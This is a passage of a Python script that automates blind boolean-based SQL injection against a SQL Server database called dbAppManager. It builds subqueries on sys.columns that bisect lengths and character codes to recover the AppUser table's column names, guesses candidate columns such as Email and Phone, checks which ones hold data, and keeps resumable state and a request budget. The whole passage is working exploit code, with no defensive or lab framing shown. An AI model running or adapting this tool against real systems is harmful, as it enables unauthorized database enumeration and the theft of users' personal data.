        'len_le': lambda mid, F=F: P_tbl_len_le(F, mid),
        'ascii_le': lambda pos, val, F=F: P_tbl_ascii_le(F, pos, val),
        'cset': lambda F=F: P_tbl_cset_other(F),
        'verify': lambda nm: P_tbl_name(nm),
    }
    ok = extract_name(ex, ctx)
    if ok and ex.get('done'):
        if ex.get('verify'):
            m['names'].append(ex['name'])
            m['prev'] = ex['name']
            add_table(ex['name'], 'more_bisect')
            print('MORE_TBL=%s' % ex['name'])
        m['cur'] = None
        save_state()



# ---------- intent 19877: AppUser remaining columns + IS NOT NULL ----------
UC_CANDS = ['Id','Guid','Avatar','Address','Gender','Birthday','BirthDate','Age','Note','Remark',
            'Description','Sort','SortOrder','IsActive','IsDeleted','Enabled','Disabled','Photo','Image',
            'NickName','UserName','FirstName','LastName','CompanyId','Department','DepartmentId',
            'Position','TenantId','OrgId','ManagerId','StaffId','EmployeeId','Sex','Tel','Mail','Zip',
            'City','Province','Country','Signature','Memo','Extra','Json']
UC_GAPS = [('g1', 'createdDt', 'Email'), ('g0', None, 'createdDt'), ('g2', 'Email', 'FullName'),
           ('g3', 'FullName', 'Phone'), ('g4', 'Phone', 'UserId'), ('g5', 'UserId', None)]
UC_MAX = int(os.environ.get('UC_BUDGET', '30'))


def _uc_cond(lo, hi):
    cond = "object_id=" + oid_expr('AppUser')
    if lo:
        cond += " AND name>N'" + esc(lo) + "'"
    if hi:
        cond += " AND name<N'" + esc(hi) + "'"
    return cond


def uc_gap_exists(lo, hi):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.columns WHERE " + _uc_cond(lo, hi) + ")>0"


def uc_gap_len_le(lo, hi, mid):
    return "(SELECT LEN(MIN(name)) FROM [dbAppManager].sys.columns WHERE " + _uc_cond(lo, hi) + ")<=%d" % mid


def uc_gap_ascii_le(lo, hi, pos, val):
    return "(SELECT ASCII(SUBSTRING(MIN(name),%d,1)) FROM [dbAppManager].sys.columns WHERE " % pos + _uc_cond(lo, hi) + ")<=%d" % val


def uc_gap_cset(lo, hi):
    return "(SELECT COUNT(*) FROM [dbAppManager].sys.columns WHERE " + _uc_cond(lo, hi) + " AND name LIKE N'%[^A-Za-z0-9_]%')>0"


def uc_nn_pred(col):
    return "(SELECT COUNT(*) FROM [dbAppManager].dbo.[AppUser] WHERE " + col + " IS NOT NULL)>0"


def phase_ucols():
    t = state['tables'].get('AppUser')
    if not t:
        return
    uc = state.setdefault('ucols', {})
    if uc.get('done'):
        return
    n0 = N
    uc.setdefault('gap', {})
    uc.setdefault('cand', {})
    uc.setdefault('nn', {})
    uc.setdefault('found', [])
    for col in ['Email', 'Phone', 'UserId', 'FullName', 'createdDt', 'Avatar']:
        if col in uc['nn']:
            continue
        if N - n0 >= UC_MAX:
            print('UC_PAUSE_NN')
            return
        r = probe_bool(uc_nn_pred(col), 'UCNN_' + col)
        uc['nn'][col] = r
        save_state()
        print('UC_NN %s=%s' % (col, r))
    for gk, lo, hi in UC_GAPS:
        if gk in uc['gap']:
            continue
        if N - n0 >= UC_MAX:
            print('UC_PAUSE_GAP')
            return
        r = probe_bool(uc_gap_exists(lo, hi), 'UCG_' + gk)
        uc['gap'][gk] = r
        save_state()
        print('UC_GAP %s=%s' % (gk, r))
    for c in UC_CANDS:
        if c in uc['cand']:
            continue
        if N - n0 >= UC_MAX:
            print('UC_PAUSE_CAND')
            return
        r = probe_bool(P_col_name('AppUser', c), 'UCC_' + short(c))
        uc['cand'][c] = r
        save_state()
        if r is True:
            if c not in uc['found']:
                uc['found'].append(c)
            print('UC_CAND_HIT=%s' % c)
    if uc.get('ex_done'):
        gk0 = uc.get('ex_gap')
        if gk0 and gk0 not in uc.setdefault('gap_ex', []):
            uc['gap_ex'].append(gk0)
        uc['ex_done'] = False
        uc['ex'] = None
        save_state()
    tgt = None
    for gk, lo, hi in UC_GAPS:
        if uc['gap'].get(gk) is not True:
            continue
        if gk in uc.get('gap_ex', []):
            continue
        fg = sorted([f for f in uc['found'] if (lo is None or f.lower() > lo.lower()) and (hi is None or f.lower() < hi.lower())])
        if fg:
            lo = fg[-1]
            sk = 'sh_' + gk
            if sk not in uc.get('shrink', {}):
                uc.setdefault('shrink', {})
                uc['shrink'][sk] = probe_bool(uc_gap_exists(lo, hi), 'UCGS_' + gk)
                save_state()
            if uc['shrink'][sk] is not True:
                if gk not in uc['gap_ex']:
                    uc['gap_ex'].append(gk)
                continue
        tgt = (gk, lo, hi)
        break
    if tgt is None:
        if all(g in uc['gap'] for g in [g[0] for g in UC_GAPS]):
            uc['done'] = True
            save_state()
        return
    gk, lo, hi = tgt
    if uc.get('ex_gap') != gk:
        uc['ex'] = new_ex()
        uc['ex_gap'] = gk
        uc['ex_bounds'] = [lo, hi]
        save_state()
    ex = uc['ex']
    b_lo, b_hi = uc['ex_bounds']
    ctx = {
        'tag': 'UCX',
        'F': None,
        'len_le': lambda mid, b_lo=b_lo, b_hi=b_hi: uc_gap_len_le(b_lo, b_hi, mid),
        'ascii_le': lambda pos, val, b_lo=b_lo, b_hi=b_hi: uc_gap_ascii_le(b_lo, b_hi, pos, val),
        'cset': lambda b_lo=b_lo, b_hi=b_hi: uc_gap_cset(b_lo, b_hi),
        'verify': lambda nm: P_col_name('AppUser', nm),
    }
    ok = extract_name(ex, ctx)
    if ok and ex.get('done'):
        if ex.get('verify'):
            if ex['name'] not in uc['found']:
                uc['found'].append(ex['name'])
            print('UC_EXTRACT=%s' % ex['name'])
        uc['ex_done'] = True
        save_state()



def summary():
    out = {
        'run_seq': RUN_SEQ, 'n': N,
        'gate': state.get('gate'),
        'tc': state.get('tc'),
        'user_ex': {k: v for k, v in (state.get('user_ex') or {}).items()
                    if k in ('name', 'verify', 'cand_hit', 'done', 'prefix', 'pos', 'charset', 'fail')},
        'kw_hits': [k for k in KW_WORDS if state['kw'].get(k) is True],
        'kw_done': state.get('kw_done'),
        'kwcand': {k: (v.get('hit') if isinstance(v, dict) else v) for k, v in state.get('kwcand', {}).items()
                   if isinstance(v, dict) and v.get('hit')},
        'tables': {},
        'more': {'names': state['more'].get('names'), 'done': state['more'].get('done')},
        'err500': len(state.get('err500', [])),
        'ucols': {k: (v if k != 'cand' else {kk: vv for kk, vv in v.items() if vv}) for k, v in (state.get('ucols') or {}).items() if k in ('gap', 'cand', 'nn', 'found', 'ex_done', 'ex_gap')},
    }
    for nm, t in state.get('tables', {}).items():
        out['tables'][nm] = {
            'via': t.get('via'),
            'dread': t.get('dread'),
            'ncol': t.get('ncol'),
            'colkw_hits': [k for k, v in t.get('colkw', {}).items() if v is True],
            'biz_hits': [k for k, v in t.get('biz', {}).items() if v is True],
            'colnames': t.get('colnames'),
            'done': t.get('done'),
        }
    return out


stop_reason = 'END'
ALL_DONE = False
try:
    phase_gate()
    if state['gate'].get('t'):
        phase_tc()
        phase_user_tbl()
        phase_ucols()
        phase_details()
        phase_kw()
        phase_kwcand()
        phase_details()
        phase_more()
        phase_details()
    ALL_DONE = bool(
        state['gate'].get('t') and state['tc'].get('done') and state['kw_done']
        and all(t.get('done') for t in state.get('tables', {}).values())
        and state['more'].get('done')
    )
except StopRun as e:
    stop_reason = getattr(e, 'reason', 'STOP')
except Exception as e:
    stop_reason = 'exc:' + type(e).__name__ + ':' + str(e)[:200]

save_state()
print('SUMMARY ' + json.dumps(dict(summary(), stop=stop_reason), ensure_ascii=False))
print('ALL_DONE=%s' % ALL_DONE)
print('DONE')
